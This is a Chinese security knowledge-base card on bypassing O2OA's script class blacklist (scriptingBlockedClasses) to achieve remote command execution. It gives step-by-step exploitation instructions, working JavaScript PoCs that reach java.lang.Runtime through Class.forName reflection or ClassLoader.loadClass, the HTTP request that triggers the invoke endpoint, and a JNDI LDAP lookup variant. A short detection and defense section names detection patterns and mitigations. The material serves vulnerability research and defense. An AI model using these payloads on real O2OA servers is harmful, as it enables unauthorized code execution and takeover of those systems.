---
id: web-java-component-o2oa-invoke-scripting-blocked-classes-reflection-classloader-bypass
title: O2OA invoke 脚本类黑名单 scriptingBlockedClasses 绕过：Runtime 被禁后用 Class.forName 反射取回，Class 再被禁后改用 ClassLoader.loadClass 继续命令执行
type: scenario
domain: web
path: web/java/component
technique: o2oa-scripting-blocked-classes-reflection-classloader-bypass
tags:
- o2oa
- oa
- java
- reflection
- classloader
- blacklist-bypass
- rce
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1061
  verified_at: '2026-12-11T04:41:13+08:00'
  notes: 已对照原文与17张图核对：登录页(图01)、CNVD-2020-18740公告(图02)、服务管理/接口配置/启用鉴权否(图03-05)、invoke execute返回root(图07)、9.0.1 docker与初始化/Windows包默认口令xadmin o2oa@2022(图08-12)、Runtime被禁TypeError(图13)、Class.forName反射成功弹计算器(图14)、issue159把java.lang.Class加入黑名单(图16)、ClassLoader.loadClass绕过与计算器(图18/20)、JNDIMap监听与Reference回连(图21)。补注：原文JNDI变体未在O2OA实测(引用外部文章)，已在卡片标注，staging草稿同步。dedup重跑无同链重复：同产品既有卡为默认口令+invoke+JNDI基础链，本卡为scriptingBlockedClasses缓解后的反射/ClassLoader绕过，属互补；staging缺dedup_review字段但skipped理由已覆盖不重复基础链的判定。原文未给该绕过的受影响版本区间(7.2.7仅指原始invoke漏洞修复)，affected_versions未设置正确
url: /docs/web/java/component/web-java-component-o2oa-invoke-scripting-blocked-classes-reflection-classloader-bypass/
draft: false
kb_aliases:
- O2OA 脚本黑名单绕过
- scriptingBlockedClasses bypass
- O2OA 反射命令执行
- O2OA ClassLoader 绕过
- CNVD-2020-18740 绕过
---

## 一句话结论

O2OA 用 `o2server/config/general.json` 的 `scriptingBlockedClasses` 类黑名单来缓解后台「接口配置」服务端 JS 的 RCE：直接把 `java.lang.Runtime`、`ProcessBuilder` 等类名加入黑名单后，`Java.type("java.lang.Runtime")` 会报 "getRuntime is not a function"；但黑名单并未封 `java.lang.Class`，脚本可用 `Class.forName("java.lang.Runtime")` 拿到被禁类再用反射 `getMethod(...).invoke(...)` 执行命令；官方临时方案把 `java.lang.Class` 也加黑后，仍可用未受限的 `ClassLoader.getSystemClassLoader().loadClass("java.lang.Runtime")` 加载被禁类继续执行——黑名单是负向清单，反射与类加载提供了等价入口，逐类封堵无法收敛。

## 原理

- **执行面**：O2OA 后台「服务管理 → 接口配置」可录入服务端 JavaScript（Nashorn 等引擎），脚本能通过 `Java.type` 取任意 Java 类；在接口配置中关闭「启用鉴权」后，可通过 `POST /x_program_center/jaxrs/invoke/<name>/execute`（JSON body）触发脚本执行。原始 invoke RCE 与默认口令链见既有卡 [[web-java-component-o2oa-default-credential-invoke-jndi-rce]]。
- **官方的缓解**：在 `general.json` 的 `scriptingBlockedClasses` 列表中硬编码禁用类名（如 `java.lang.Runtime`、`java.lang.ProcessBuilder`、`java.lang.System`、`java.io.File`、`java.net.Socket`/`URL`、`java.nio.file.Files` 等），脚本引擎在解析类时按名单拦截。被禁后原 payload `java.lang.Runtime.getRuntime().exec(...)` 直接报错。
- **绕过一（反射）**：黑名单只按“脚本直接引用的类名”过滤，`java.lang.Class` 不在名单内。`Class.forName("java.lang.Runtime")` 返回目标类的 `Class` 对象，再 `getMethod("getRuntime").invoke(null)` 取得 Runtime 单例、`getMethod("exec", String).invoke(obj, cmd)` 执行命令。整个过程脚本里只出现 `Class`/`Method`/`String` 等未禁类名，被禁类名只作为字符串参数传入，名单匹配失效。
- **绕过二（类加载）**：官方把 `java.lang.Class` 也加入 `scriptingBlockedClasses`（GitHub issue 159 评论的临时方案：改 `o2server/config/general.json` 后重启）后，反射入口被堵；但 `java.lang.ClassLoader` 未禁用，`ClassLoader.getSystemClassLoader().loadClass("java.lang.Runtime")` 同样能拿到被禁类的 `Class`，后续反射调用与绕过一相同，命令继续可执行。
- **绕过三（JNDI，变体）**：`javax.naming.InitialContext` 不在名单中，`InitialContext.doLookup("ldap://...")` 可外连恶意 LDAP 返回反序列化 gadget 执行命令（需出网与可用 gadget），即既有 O2OA JNDI 链在黑名单下的复用。原文仅给出脚本写法并引用外部文章演示，未在 O2OA 环境实测该变体（图 21 仅为 JNDIMap 监听与 Reference 回连片段）。
- **本质**：黑名单是在 JS 引擎层对类名做负向枚举；Java 的反射、`ClassLoader`、JNDI、`ScriptEngineManager` 等都能间接触达被禁能力，且每个未列出的类都可能是新入口。只有正向白名单（ClassFilter/仅允许业务类）、移除脚本执行面或进程级隔离才能收敛。

## 触发条件

- 攻击者已取得 O2OA 管理员权限（默认口令、撞库或其它入口；默认口令链见关联卡），且后台「服务管理/接口配置」未裁剪、脚本引擎可访问 `Java.type`。
- 目标已配置 `scriptingBlockedClasses` 黑名单（被修复过的版本）——本手法正是针对该缓解的绕过。
- 触发接口可访问：接口「启用鉴权」为否，或攻击者持有调用所需鉴权。
- 目标进程以高权限运行（原文环境为 root/系统服务用户），命令执行后果严重。

## 利用步骤

1. 登录后台，进入「服务管理 → 接口配置」，新建/编辑一个脚本接口（如名称 `123`），把「启用鉴权」设为否。
2. 先用直连 payload 验证黑名单：脚本中 `Java.type("java.lang.Runtime").getRuntime().exec("whoami")`；若返回 `...Runtime.getRuntime is not a function` 说明 Runtime 已被禁（原文错误示例）。
3. 反射绕过：用 `Class.forName` + `getMethod`/`invoke` 取 Runtime 并执行命令（PoC 片段一）。
4. 若 `Class` 也被加入黑名单（issue 159 临时修复），改用 `ClassLoader.getSystemClassLoader().loadClass("java.lang.Runtime")` 取 Class 再反射执行（PoC 片段二）。
5. 通过 `POST /x_program_center/jaxrs/invoke/<name>/execute`（JSON `{}`）触发；响应 `{"type":"success"...}` 且目标机弹出计算器/命令回显即验证成功。
6. 也可改用 `InitialContext.doLookup` 走 JNDI gadget（参考关联卡），或继续寻找黑名单未覆盖的类/接口。

## PoC

```js
// 片段一：Class 未被禁时，用反射取回被黑名单禁用的 Runtime
var clazz = Java.type("java.lang.Class");
var rt = clazz.forName("java.lang.Runtime");
var getRuntime = rt.getMethod("getRuntime");
var exec = rt.getMethod("exec", Java.type("java.lang.String"));
exec.invoke(getRuntime.invoke(null), "calc.exe");
```

```js
// 片段二：Class 也被禁后，经系统 ClassLoader 加载被禁类再反射执行
var loader = Java.type("java.lang.ClassLoader").getSystemClassLoader();
var rt = loader.loadClass("java.lang.Runtime");
var getRuntime = rt.getDeclaredMethod("getRuntime");
var exec = rt.getDeclaredMethod("exec", Java.type("java.lang.String"));
exec.invoke(getRuntime.invoke(null), "calc");
```

```http
POST /x_program_center/jaxrs/invoke/123/execute HTTP/1.1
Host: target:20030
Content-Type: application/json

{}
```

## 变体与关联

- 基础链（默认口令 + invoke 脚本 + JNDI）：[[web-java-component-o2oa-default-credential-invoke-jndi-rce]]；本卡是该链被 `scriptingBlockedClasses` 缓解后的继续绕过。
- 同产品其它入口：[[web-java-component-o2oa-nodeagent-20010-unauth-syncfile-war-rce]]（nodeAgent 未授权同步文件部署 war）。
- 同类“类黑名单可被反射/类加载绕过”思想：[[binary-pwn-sandbox-escape-graalvm-urlclassloader-blacklist-bypass]]（GraalVM 黑名单经 URLClassLoader 绕过）；黑名单越补越长仍是负向清单，Java 反射/类加载/JNDI 是通用旁路。
- 边界：目标若改为正向白名单（如 JS 引擎 ClassFilter 只允许业务类）、彻底禁用脚本接口、或以低权限账户+出网限制运行，本链失效；JDK 版本影响 Nashorn 可用性与 JNDI gadget 选择，但不改变黑名单绕过逻辑。

## 检测与防御

- 检测：invoke 脚本中出现 `Class.forName`、`getMethod`/`getDeclaredMethod`、`invoke(`、`ClassLoader`、`loadClass`、`InitialContext`/`doLookup` 等组合；对 `/x_program_center/jaxrs/invoke/*/execute` 的异常 POST（尤其「启用鉴权=否」的接口）；o2server 进程异常创建子进程（calc/cmd/whoami）或外连 LDAP/RMI 端口。
- 防御：不要依赖 `scriptingBlockedClasses` 黑名单，改用脚本引擎正向白名单（ClassFilter 仅放行业务类）或直接关闭接口脚本能力；后台强口令并限制来源 IP；以低权限账户运行 o2server；限制服务器主动外连；对 `general.json` 的 `scriptingBlockedClasses` 变更加审计（攻击者若获权也可能改写名单）。
